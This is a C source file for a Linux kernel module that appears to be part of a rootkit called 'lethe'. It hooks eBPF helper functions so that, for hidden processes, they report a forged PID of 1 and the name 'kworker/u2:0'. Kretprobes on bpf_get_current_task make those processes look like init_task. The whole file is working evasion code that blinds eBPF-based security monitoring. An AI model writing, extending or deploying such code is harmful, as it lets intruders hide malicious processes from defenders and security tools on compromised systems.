#include <linux/module.h>
#include <linux/sched.h>
#include <linux/pid.h>
#include <linux/string.h>
#include <linux/init_task.h>
#include <linux/kprobes.h>

#include "sys_hooks.h"
#include "bpf_shim.h"

#define FORGE_ID 1ULL
static const char forge_comm[] = "kworker/u2:0";

u64 (*orig_bpf_get_current_pid_tgid)(void);
u64 (*orig_bpf_get_current_comm)(u64, u64, u64, u64, u64);

u64 hooked_bpf_get_current_pid_tgid(void)
{
	if (pid_is_hidden(task_tgid_vnr(current)))
		return (FORGE_ID << 32) | FORGE_ID;
	return orig_bpf_get_current_pid_tgid();
}

u64 hooked_bpf_get_current_comm(u64 r1, u64 r2, u64 r3, u64 r4, u64 r5)
{
	if (pid_is_hidden(task_tgid_vnr(current))) {
		char *buf = (char *)(unsigned long)r1;
		u32 size = (u32)r2;

		if (buf && size > 0)
			strscpy(buf, forge_comm, size);
		return 0;
	}
	return orig_bpf_get_current_comm(r1, r2, r3, r4, r5);
}

static int kret_get_task(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	if (pid_is_hidden(task_tgid_vnr(current)))
		regs_set_return_value(regs, (unsigned long)&init_task);
	return 0;
}

static struct kretprobe krp_get_current_task = {
	.kp.symbol_name = "bpf_get_current_task",
	.handler = kret_get_task,
	.maxactive = 32,
};

static struct kretprobe krp_get_current_task_btf = {
	.kp.symbol_name = "bpf_get_current_task_btf",
	.handler = kret_get_task,
	.maxactive = 32,
};

int bpf_shim_kretprobe_init(void)
{
	int err;
	err = register_kretprobe(&krp_get_current_task);
	if (err)
		pr_warn("lethe: kretprobe bpf_get_current_task failed (%d)\n", err);
	err = register_kretprobe(&krp_get_current_task_btf);
	if (err)
		pr_warn("lethe: kretprobe bpf_get_current_task_btf failed (%d)\n", err);

	return 0;
}

void bpf_shim_kretprobe_exit(void)
{
	unregister_kretprobe(&krp_get_current_task);
	unregister_kretprobe(&krp_get_current_task_btf);
}
